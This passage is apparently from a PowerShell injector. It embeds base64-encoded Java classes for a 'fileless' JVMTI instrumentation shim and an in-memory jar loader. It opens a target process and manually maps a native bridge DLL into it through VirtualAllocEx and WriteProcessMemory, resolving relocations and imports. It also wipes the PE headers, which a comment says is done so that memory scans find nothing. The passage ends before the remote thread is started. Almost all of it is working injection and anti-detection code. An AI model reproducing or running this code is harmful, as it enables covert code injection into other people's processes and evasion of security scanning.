$shimBytes   = [Convert]::FromBase64String('yv66vgAAAEEAVwoAAgADBwAEDAAFAAYBABBqYXZhL2xhbmcvT2JqZWN0AQAGPGluaXQ+AQADKClWCgAIAAkHAAoMAAsADAEAHWZpbGVsZXNzL0p2bXRpSW5zdHJ1bWVudGF0aW9uAQAPbkFkZFRyYW5zZm9ybWVyAQAvKExqYXZhL2xhbmcvaW5zdHJ1bWVudC9DbGFzc0ZpbGVUcmFuc2Zvcm1lcjtaKVYKAAgADgwADwAQAQASblJlbW92ZVRyYW5zZm9ybWVyAQAuKExqYXZhL2xhbmcvaW5zdHJ1bWVudC9DbGFzc0ZpbGVUcmFuc2Zvcm1lcjspWgoACAASDAATABQBABNuUmV0cmFuc2Zvcm1DbGFzc2VzAQAVKFtMamF2YS9sYW5nL0NsYXNzOylWBwAWAQAnamF2YS9sYW5nL1Vuc3VwcG9ydGVkT3BlcmF0aW9uRXhjZXB0aW9uCAAYAQAPcmVkZWZpbmVDbGFzc2VzCgAVABoMAAUAGwEAFShMamF2YS9sYW5nL1N0cmluZzspVgoACAAdDAAeAB8BABJuSXNNb2RpZmlhYmxlQ2xhc3MBABQoTGphdmEvbGFuZy9DbGFzczspWgoACAAhDAAiACMBABRuR2V0QWxsTG9hZGVkQ2xhc3NlcwEAFCgpW0xqYXZhL2xhbmcvQ2xhc3M7CgAIACUMACYAJwEAFG5HZXRJbml0aWF0ZWRDbGFzc2VzAQArKExqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7KVtMamF2YS9sYW5nL0NsYXNzOwoACAApDAAqACsBAA5uR2V0T2JqZWN0U2l6ZQEAFShMamF2YS9sYW5nL09iamVjdDspSggALQEAImFwcGVuZFRvQm9vdHN0cmFwQ2xhc3NMb2FkZXJTZWFyY2gIAC8BAB9hcHBlbmRUb1N5c3RlbUNsYXNzTG9hZGVyU2VhcmNoCAAxAQAVc2V0TmF0aXZlTWV0aG9kUHJlZml4CAAzAQAOcmVkZWZpbmVNb2R1bGUHADUBACRqYXZhL2xhbmcvaW5zdHJ1bWVudC9JbnN0cnVtZW50YXRpb24BAARDb2RlAQAPTGluZU51bWJlclRhYmxlAQAJU2lnbmF0dXJlAQAXKClbTGphdmEvbGFuZy9DbGFzczwqPjsBABcoTGphdmEvbGFuZy9DbGFzczwqPjspWgEACkV4Y2VwdGlvbnMHAD0BAC9qYXZhL2xhbmcvaW5zdHJ1bWVudC9Vbm1vZGlmaWFibGVDbGFzc0V4Y2VwdGlvbgEAGChbTGphdmEvbGFuZy9DbGFzczwqPjspVgEALihMamF2YS9sYW5nL0NsYXNzTG9hZGVyOylbTGphdmEvbGFuZy9DbGFzczwqPjsBAA5hZGRUcmFuc2Zvcm1lcgEALihMamF2YS9sYW5nL2luc3RydW1lbnQvQ2xhc3NGaWxlVHJhbnNmb3JtZXI7KVYBABFyZW1vdmVUcmFuc2Zvcm1lcgEAHWlzUmV0cmFuc2Zvcm1DbGFzc2VzU3VwcG9ydGVkAQADKClaAQAScmV0cmFuc2Zvcm1DbGFzc2VzAQAaaXNSZWRlZmluZUNsYXNzZXNTdXBwb3J0ZWQBACooW0xqYXZhL2xhbmcvaW5zdHJ1bWVudC9DbGFzc0RlZmluaXRpb247KVYHAEkBACBqYXZhL2xhbmcvQ2xhc3NOb3RGb3VuZEV4Y2VwdGlvbgEAEWlzTW9kaWZpYWJsZUNsYXNzAQATZ2V0QWxsTG9hZGVkQ2xhc3NlcwEAE2dldEluaXRpYXRlZENsYXNzZXMBAA1nZXRPYmplY3RTaXplAQAaKExqYXZhL3V0aWwvamFyL0phckZpbGU7KVYBAB1pc05hdGl2ZU1ldGhvZFByZWZpeFN1cHBvcnRlZAEAQChMamF2YS9sYW5nL2luc3RydW1lbnQvQ2xhc3NGaWxlVHJhbnNmb3JtZXI7TGphdmEvbGFuZy9TdHJpbmc7KVYBAGAoTGphdmEvbGFuZy9Nb2R1bGU7TGphdmEvdXRpbC9TZXQ7TGphdmEvdXRpbC9NYXA7TGphdmEvdXRpbC9NYXA7TGphdmEvdXRpbC9TZXQ7TGphdmEvdXRpbC9NYXA7KVYBATQoTGphdmEvbGFuZy9Nb2R1bGU7TGphdmEvdXRpbC9TZXQ8TGphdmEvbGFuZy9Nb2R1bGU7PjtMamF2YS91dGlsL01hcDxMamF2YS9sYW5nL1N0cmluZztMamF2YS91dGlsL1NldDxMamF2YS9sYW5nL01vZHVsZTs+Oz47TGphdmEvdXRpbC9NYXA8TGphdmEvbGFuZy9TdHJpbmc7TGphdmEvdXRpbC9TZXQ8TGphdmEvbGFuZy9Nb2R1bGU7Pjs+O0xqYXZhL3V0aWwvU2V0PExqYXZhL2xhbmcvQ2xhc3M8Kj47PjtMamF2YS91dGlsL01hcDxMamF2YS9sYW5nL0NsYXNzPCo+O0xqYXZhL3V0aWwvTGlzdDxMamF2YS9sYW5nL0NsYXNzPCo+Oz47PjspVgEAEmlzTW9kaWZpYWJsZU1vZHVsZQEAFShMamF2YS9sYW5nL01vZHVsZTspWgEAClNvdXJjZUZpbGUBABlKdm10aUluc3RydW1lbnRhdGlvbi5qYXZhADEACAACAAEANAAAABkAAQAFAAYAAQA2AAAAHQABAAEAAAAFKrcAAbEAAAABADcAAAAGAAEAAAAWAQoACwAMAAABCgAPABAAAAEKACIAIwABADgAAAACADkBCgAeAB8AAQA4AAAAAgA6AQoAEwAUAAIAOwAAAAQAAQA8ADgAAAACAD4BCgAmACcAAQA4AAAAAgA/AQoAKgArAAAAAQBAAAwAAQA2AAAAIgACAAMAAAAGKxy4AAexAAAAAQA3AAAACgACAAAAIgAFACMAAQBAAEEAAQA2AAAAIgACAAIAAAAGKwO4AAexAAAAAQA3AAAACgACAAAAJwAFACgAAQBCABAAAQA2AAAAHQABAAIAAAAFK7gADawAAAABADcAAAAGAAEAAAAsAAEAQwBEAAEANgAAABoAAQABAAAAAgSsAAAAAQA3AAAABgABAAAAMQCBAEUAFAADADYAAAAhAAEAAgAAAAUruAARsQAAAAEANwAAAAoAAgAAADYABAA3ADsAAAAEAAEAPAA4AAAAAgA+AAEARgBEAAEANgAAABoAAQABAAAAAgOsAAAAAQA3AAAABgABAAAAOwCBABgARwACADYAAAAiAAMAAgAAAAq7ABVZEhe3ABm/AAAAAQA3AAAABgABAAAAQQA7AAAABgACAEgAPAABAEoAHwACADYAAAAdAAEAAgAAAAUruAAcrAAAAAEANwAAAAYAAQAAAEYAOAAAAAIAOgABAEsAIwACADYAAAAcAAEAAQAAAAS4ACCwAAAAAQA3AAAABgABAAAASwA4AAAAAgA5AAEATAAnAAIANgAAAB0AAQACAAAABSu4ACSwAAAAAQA3AAAABgABAAAAUAA4AAAAAgA/AAEATQArAAEANgAAAB0AAgACAAAABSu4ACitAAAAAQA3AAAABgABAAAAVQABAC0ATgABADYAAAAiAAMAAgAAAAq7ABVZEiy3ABm/AAAAAQA3AAAABgABAAAAWgABAC8ATgABADYAAAAiAAMAAgAAAAq7ABVZEi63ABm/AAAAAQA3AAAABgABAAAAXwABAE8ARAABADYAAAAaAAEAAQAAAAIDrAAAAAEANwAAAAYAAQAAAGQAAQAxAFAAAQA2AAAAIgADAAMAAAAKuwAVWRIwtwAZvwAAAAEANwAAAAYAAQAAAGkAAQAzAFEAAgA2AAAAIgADAAcAAAAKuwAVWRIytwAZvwAAAAEANwAAAAYAAQAAAHMAOAAAAAIAUgABAFMAVAABADYAAAAaAAEAAgAAAAIDrAAAAAEANwAAAAYAAQAAAHgAAQBVAAAAAgBW')
$memJarBytes = [Convert]::FromBase64String('yv66vgAAAEEBAwoAAgADBwAEDAAFAAYBABVqYXZhL2xhbmcvQ2xhc3NMb2FkZXIBAAY8aW5pdD4BABooTGphdmEvbGFuZy9DbGFzc0xvYWRlcjspVgcACAEAEWphdmEvdXRpbC9IYXNoTWFwCgAHAAoMAAUACwEAAygpVgkADQAOBwAPDAAQABEBAA9maWxlbGVzcy9NZW1KYXIBAAdlbnRyaWVzAQAPTGphdmEvdXRpbC9NYXA7BwATAQAQamF2YS9sYW5nL09iamVjdAoAEgAKCQANABYMABcAGAEACmRlZmluZUxvY2sBABJMamF2YS9sYW5nL09iamVjdDsHABoBABNqYXZhL2lvL0lPRXhjZXB0aW9uCAAcAQAJZW1wdHkgamFyCgAZAB4MAAUAHwEAFShMamF2YS9sYW5nL1N0cmluZzspVgoADQAhDAAiACMBAARyZWFkAQAFKFtCKVYLACUAJgcAJwwAKAApAQANamF2YS91dGlsL01hcAEAB2lzRW1wdHkBAAMoKVoIACsBABJqYXIgaGFzIG5vIGVudHJpZXMKAA0ALQwALgAvAQAZZmluZEVuZE9mQ2VudHJhbERpcmVjdG9yeQEABShbQilJCAAxAQARbm90IGEgemlwIGFyY2hpdmUKAA0AMwwANAA1AQADdTE2AQAGKFtCSSlJCgANADcMADgAOQEAA3UzMgEABihbQkkpSggAOwEAFWJhZCBjZW50cmFsIGRpcmVjdG9yeQUAAAAAAgFLUAcAPwEAEGphdmEvbGFuZy9TdHJpbmcJAEEAQgcAQwwARABFAQAhamF2YS9uaW8vY2hhcnNldC9TdGFuZGFyZENoYXJzZXRzAQAFVVRGXzgBABpMamF2YS9uaW8vY2hhcnNldC9DaGFyc2V0OwoAPgBHDAAFAEgBACEoW0JJSUxqYXZhL25pby9jaGFyc2V0L0NoYXJzZXQ7KVYIAEoBAAEvCgA+AEwMAE0ATgEACGVuZHNXaXRoAQAVKExqYXZhL2xhbmcvU3RyaW5nOylaBQAAAAD/////EgAAAFIMAFMAVAEAF21ha2VDb25jYXRXaXRoQ29uc3RhbnRzAQAmKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL1N0cmluZzsFAAAAAAAAAB4FAAAAAAQDS1ASAAEAUhIAAgBSCgBcAF0HAF4MAF8AYAEAEGphdmEvbGFuZy9TeXN0ZW0BAAlhcnJheWNvcHkBACooTGphdmEvbGFuZy9PYmplY3Q7SUxqYXZhL2xhbmcvT2JqZWN0O0lJKVYKAA0AYgwAYwBkAQAHaW5mbGF0ZQEACShbQklJSSlbQhIAAwBmDABTAGcBACcoSUxqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL1N0cmluZzsLACUAaQwAagBrAQADcHV0AQA4KExqYXZhL2xhbmcvT2JqZWN0O0xqYXZhL2xhbmcvT2JqZWN0OylMamF2YS9sYW5nL09iamVjdDsIAG0BABtjZW50cmFsIGRpcmVjdG9yeSB0cnVuY2F0ZWQHAG8BABZqYXZhL3V0aWwvemlwL0luZmxhdGVyCgBuAHEMAAUAcgEABChaKVYKAG4AdAwAdQB2AQAIc2V0SW5wdXQBAAcoW0JJSSlWBwB4AQAdamF2YS9pby9CeXRlQXJyYXlPdXRwdXRTdHJlYW0KAHcAegwABQB7AQAEKEkpVgoAbgB9DAB+ACkBAAhmaW5pc2hlZAoAbgCADABjAC8KAG4AggwAgwApAQAKbmVlZHNJbnB1dAoAbgCFDACGACkBAA9uZWVkc0RpY3Rpb25hcnkKAHcAiAwAiQB2AQAFd3JpdGUKAHcAiwwAjACNAQALdG9CeXRlQXJyYXkBAAQoKVtCCgBuAI8MAJAACwEAA2VuZAcAkgEAIWphdmEvdXRpbC96aXAvRGF0YUZvcm1hdEV4Y2VwdGlvbggAlAEAEmJhZCBkZWZsYXRlIHN0cmVhbQoAGQCWDAAFAJcBACooTGphdmEvbGFuZy9TdHJpbmc7TGphdmEvbGFuZy9UaHJvd2FibGU7KVYDAAD//woAmgCbBwCcDACdAJ4BAA5qYXZhL2xhbmcvTWF0aAEAA21heAEABShJSSlJBQAAAAAGBUtQBQAAAAAAAAD/CgA+AKQMAKUApgEAB3JlcGxhY2UBABYoQ0MpTGphdmEvbGFuZy9TdHJpbmc7EgAEAFILACUAqQwAqgCrAQADZ2V0AQAmKExqYXZhL2xhbmcvT2JqZWN0OylMamF2YS9sYW5nL09iamVjdDsHAK0BAAJbQgcArwEAIGphdmEvbGFuZy9DbGFzc05vdEZvdW5kRXhjZXB0aW9uCgCuAB4KAA0AsgwAswC0AQAPZmluZExvYWRlZENsYXNzAQAlKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL0NsYXNzOwoADQC2DAC3ALgBAAtkZWZpbmVDbGFzcwEAKShMamF2YS9sYW5nL1N0cmluZztbQklJKUxqYXZhL2xhbmcvQ2xhc3M7CgANALoMALsAVAEABXN0cmlwBwC9AQAcamF2YS9pby9CeXRlQXJyYXlJbnB1dFN0cmVhbQoAvAC/DAAFACMKAAIAwQwAwgDDAQATZ2V0UmVzb3VyY2VBc1N0cmVhbQEAKShMamF2YS9sYW5nL1N0cmluZzspTGphdmEvaW8vSW5wdXRTdHJlYW07CwAlAMUMAMYAxwEAC2NvbnRhaW5zS2V5AQAVKExqYXZhL2xhbmcvT2JqZWN0OylaCgACAMkMAMoAywEAC2dldFJlc291cmNlAQAiKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9uZXQvVVJMOwoAPgDNDADOAE4BAApzdGFydHNXaXRoCgA+ANAMANEA0gEACXN1YnN0cmluZwEAFShJKUxqYXZhL2xhbmcvU3RyaW5nOwEACEVPQ0RfU0lHAQABSQEADUNvbnN0YW50VmFsdWUDBgVLUAEAC0NFTlRSQUxfU0lHAwIBS1ABAAlMT0NBTF9TSUcDBANLUAEACVNpZ25hdHVyZQEAJUxqYXZhL3V0aWwvTWFwPExqYXZhL2xhbmcvU3RyaW5nO1tCPjsBABwoW0JMamF2YS9sYW5nL0NsYXNzTG9hZGVyOylWAQAEQ29kZQEAD0xpbmVOdW1iZXJUYWJsZQEADVN0YWNrTWFwVGFibGUBAApFeGNlcHRpb25zBwDjAQATamF2YS9sYW5nL1Rocm93YWJsZQEACWZpbmRDbGFzcwcA5gEAD2phdmEvbGFuZy9DbGFzcwEAKChMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9DbGFzczwqPjsHAOkBAAxqYXZhL25ldC9VUkwBAApTb3VyY2VGaWxlAQALTWVtSmFyLmphdmEBABBCb290c3RyYXBNZXRob2RzCADuAQAaemlwNjQgZW50cnkgdW5zdXBwb3J0ZWQ6IAEIAPABABNiYWQgbG9jYWwgaGVhZGVyOiABCADyAQASdHJ1bmNhdGVkIGVudHJ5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')

$ACCESS = [uint32]0x043A  # CREATE_THREAD|QUERY_INFO|VM_OPERATION|VM_WRITE|VM_READ
$hProc = [IntPtr](N 'OpenProcess' @($ACCESS, $false, [uint32]$TargetPid))
if ($hProc.ToInt64() -eq 0) { throw ("OpenProcess failed: " + (LastError)) }

$script:remote = @()
function Write-Remote([byte[]]$data) {
    $local = [Runtime.InteropServices.Marshal]::AllocHGlobal($data.Length)
    [Runtime.InteropServices.Marshal]::Copy($data, 0, $local, $data.Length)
    $remote = [IntPtr](N 'VirtualAllocEx' @($hProc, [IntPtr]::Zero, [uint64]$data.Length, [uint32]0x3000, [uint32]0x04))
    if ($remote.ToInt64() -eq 0) {
        [Runtime.InteropServices.Marshal]::FreeHGlobal($local)
        throw ("VirtualAllocEx failed: " + (LastError))
    }
    $ok = [bool](N 'WriteProcessMemory' @($hProc, $remote, $local, [uint64]$data.Length, [IntPtr]::Zero))
    [Runtime.InteropServices.Marshal]::FreeHGlobal($local)
    if (-not $ok) { throw ("WriteProcessMemory failed: " + (LastError)) }
    $script:remote += $remote
    return $remote
}

# ---------------------------------------------------------------------------
# map bridge.dll: headers, sections, relocations, imports
# ---------------------------------------------------------------------------
function Read-AsciiZ([byte[]]$buf, [int]$off) {
    $end = $off
    while ($end -lt $buf.Length -and $buf[$end] -ne 0) { $end++ }
    return [Text.Encoding]::ASCII.GetString($buf, $off, $end - $off)
}

$b = $bridgeBytes
if ([BitConverter]::ToUInt16($b, 0) -ne 0x5A4D) { throw "bridge is not a PE" }
$nt = [BitConverter]::ToInt32($b, 0x3C)
if ([BitConverter]::ToUInt32($b, $nt) -ne 0x00004550) { throw "bad PE signature" }
$fh = $nt + 4
$numSec = [BitConverter]::ToUInt16($b, $fh + 2)
$optSize = [BitConverter]::ToUInt16($b, $fh + 16)
$opt = $fh + 20
if ([BitConverter]::ToUInt16($b, $opt) -ne 0x20B) { throw "bridge is not PE32+" }
$imageBase  = [BitConverter]::ToUInt64($b, $opt + 24)
$entryRva   = [BitConverter]::ToUInt32($b, $opt + 16)
$sizeImage  = [BitConverter]::ToUInt32($b, $opt + 56)
$sizeHdrs   = [BitConverter]::ToUInt32($b, $opt + 60)
$relocRva   = [BitConverter]::ToUInt32($b, $opt + 112 + 5 * 8)
$relocSize  = [BitConverter]::ToUInt32($b, $opt + 112 + 5 * 8 + 4)
$importRva  = [BitConverter]::ToUInt32($b, $opt + 112 + 1 * 8)
$importSize = [BitConverter]::ToUInt32($b, $opt + 112 + 1 * 8 + 4)
$secTable = $opt + $optSize

$image = New-Object byte[] $sizeImage
[Array]::Copy($b, 0, $image, 0, $sizeHdrs)
$sections = @()
for ($i = 0; $i -lt $numSec; $i++) {
    $s = $secTable + $i * 40
    $vsize = [BitConverter]::ToUInt32($b, $s + 8)
    $va    = [BitConverter]::ToUInt32($b, $s + 12)
    $raw   = [BitConverter]::ToUInt32($b, $s + 16)
    $ptr   = [BitConverter]::ToUInt32($b, $s + 20)
    $chars = [BitConverter]::ToUInt32($b, $s + 36)
    if ($raw -gt 0) { [Array]::Copy($b, $ptr, $image, $va, $raw) }
    $sections += ,@($va, $vsize, $chars)
}

$remoteBase = [IntPtr](N 'VirtualAllocEx' @($hProc, [IntPtr]::Zero, [uint64]$sizeImage, [uint32]0x3000, [uint32]0x04))
if ($remoteBase.ToInt64() -eq 0) { throw ("VirtualAllocEx(image) failed: " + (LastError)) }
# The bridge image stays mapped for the life of the target. It holds the
# JVMTI ClassFileLoadHook callback and the shim's native methods; freeing it
# leaves the VM calling into an unmapped page on the next class load.


$delta = [int64]$remoteBase.ToInt64() - [int64]$imageBase
if ($delta -ne 0 -and $relocSize -gt 0) {
    $pos = [int]$relocRva
    $end = $pos + [int]$relocSize
    while ($pos -lt $end) {
        $blockRva = [BitConverter]::ToUInt32($image, $pos)
        $blockSize = [BitConverter]::ToUInt32($image, $pos + 4)
        if ($blockSize -eq 0) { break }
        $count = [int](($blockSize - 8) / 2)
        for ($i = 0; $i -lt $count; $i++) {
            $item = [BitConverter]::ToUInt16($image, $pos + 8 + $i * 2)
            $type = $item -shr 12
            $off  = $item -band 0x0FFF
            $addr = [int]$blockRva + $off
            if ($type -eq 10) {
                $val = [BitConverter]::ToUInt64($image, $addr)
                $val = [uint64]([int64]$val + $delta)
                [Array]::Copy([BitConverter]::GetBytes($val), 0, $image, $addr, 8)
            } elseif ($type -eq 3) {
                $val = [BitConverter]::ToUInt32($image, $addr)
                $val = [uint32]([int64]$val + $delta)
                [Array]::Copy([BitConverter]::GetBytes($val), 0, $image, $addr, 4)
            }
        }
        $pos += [int]$blockSize
    }
}

if ($importSize -gt 0) {
    $pos = [int]$importRva
    while ($true) {
        $oft   = [BitConverter]::ToUInt32($image, $pos)
        $nameRva = [BitConverter]::ToUInt32($image, $pos + 12)
        $ft    = [BitConverter]::ToUInt32($image, $pos + 16)
        if ($nameRva -eq 0) { break }
        $module = Read-AsciiZ $image ([int]$nameRva)
        $hmod = [IntPtr](N 'GetModuleHandleA' @($module))
        if ($hmod.ToInt64() -eq 0) { $hmod = [IntPtr](N 'LoadLibraryA' @($module)) }
        if ($hmod.ToInt64() -eq 0) { throw "module not found: $module" }

        $thunkRva = if ($oft -ne 0) { $oft } else { $ft }
        $i = 0
        while ($true) {
            $thunk = [BitConverter]::ToUInt64($image, [int]$thunkRva + $i * 8)
            if ($thunk -eq 0) { break }
            if (($thunk -band 0x8000000000000000) -ne 0) {
                $ord = [IntPtr]([int64]($thunk -band 0xFFFF))
                $addr = [IntPtr](N 'GetProcAddressOrdinal' @($hmod, $ord))
            } else {
                $byName = [int]($thunk -band 0x7FFFFFFF)
                $func = Read-AsciiZ $image ($byName + 2)
                $addr = [IntPtr](N 'GetProcAddress' @($hmod, $func))
            }
            if ($addr.ToInt64() -eq 0) { throw "import not found in $module" }
            [Array]::Copy([BitConverter]::GetBytes([uint64]$addr.ToInt64()), 0, $image, [int]$ft + $i * 8, 8)
            $i++
        }
        $pos += 20
    }
}

$hImage = [Runtime.InteropServices.Marshal]::AllocHGlobal($sizeImage)
[Runtime.InteropServices.Marshal]::Copy($image, 0, $hImage, $sizeImage)
$ok = [bool](N 'WriteProcessMemory' @($hProc, $remoteBase, $hImage, [uint64]$sizeImage, [IntPtr]::Zero))
[Runtime.InteropServices.Marshal]::FreeHGlobal($hImage)
if (-not $ok) { throw ("WriteProcessMemory(image) failed: " + (LastError)) }

$oldProt = [Runtime.InteropServices.Marshal]::AllocHGlobal(4)
foreach ($sec in $sections) {
    $va = $sec[0]; $vsize = $sec[1]; $chars = $sec[2]
    $prot = [uint32]0x02
    if (($chars -band 0x20000000) -ne 0) {
        $prot = if (($chars -band 0x80000000) -ne 0) { [uint32]0x40 } else { [uint32]0x20 }
    } elseif (($chars -band 0x80000000) -ne 0) {
        $prot = [uint32]0x04
    }
    $addr = [IntPtr]([int64]$remoteBase.ToInt64() + $va)
    [void](N 'VirtualProtectEx' @($hProc, $addr, [uint64]$vsize, $prot, $oldProt))
}

# wipe PE headers so a memory scan finds no MZ/PE
$zero = New-Object byte[] $sizeHdrs
$hz = [Runtime.InteropServices.Marshal]::AllocHGlobal($sizeHdrs)
[Runtime.InteropServices.Marshal]::Copy($zero, 0, $hz, $sizeHdrs)
[void](N 'VirtualProtectEx' @($hProc, $remoteBase, [uint64]$sizeHdrs, [uint32]0x04, $oldProt))
[void](N 'WriteProcessMemory' @($hProc, $remoteBase, $hz, [uint64]$sizeHdrs, [IntPtr]::Zero))
[void](N 'VirtualProtectEx' @($hProc, $remoteBase, [uint64]$sizeHdrs, [uint32]0x02, $oldProt))
[Runtime.InteropServices.Marshal]::FreeHGlobal($hz)
[Runtime.InteropServices.Marshal]::FreeHGlobal($oldProt)

$entry = [IntPtr]([int64]$remoteBase.ToInt64() + $entryRva)

# ---------------------------------------------------------------------------
# write blobs + BridgeArgs
# ---------------------------------------------------------------------------
$rJar  = Write-Remote $jar
$rShim = Write-Remote $shimBytes
$rMem  = Write-Remote $memJarBytes
$optBytes = [Text.Encoding]::UTF8.GetBytes($Options + [char]0)
$rOpts = Write-Remote $optBytes

$argsBuf = New-Object byte[] 576
function Put-Ptr([byte[]]$buf, [int]$off, [IntPtr]$p) {
    [Array]::Copy([BitConverter]::GetBytes([uint64]$p.ToInt64()), 0, $buf, $off, 8)
}
function Put-U32([byte[]]$buf, [int]$off, [uint32]$v) {
    [Array]::Copy([BitConverter]::GetBytes($v), 0, $buf, $off, 4)
}
Put-Ptr $argsBuf 0  $rJar
Put-U32 $argsBuf 8  ([uint32]$jar.Length)
Put-Ptr $argsBuf 16 $rShim
Put-U32 $argsBuf 24 ([uint32]$shimBytes.Length)
Put-Ptr $argsBuf 32 $rMem
Put-U32 $argsBuf 40 ([uint32]$memJarBytes.Length)
Put-Ptr $argsBuf 48 $rOpts
Put-U32 $argsBuf 56 ([uint32]::MaxValue)
$rArgs = Write-Remote $argsBuf

# ---------------------------------------------------------------------------
# start + wait + read status
# ---------------------------------------------------------------------------
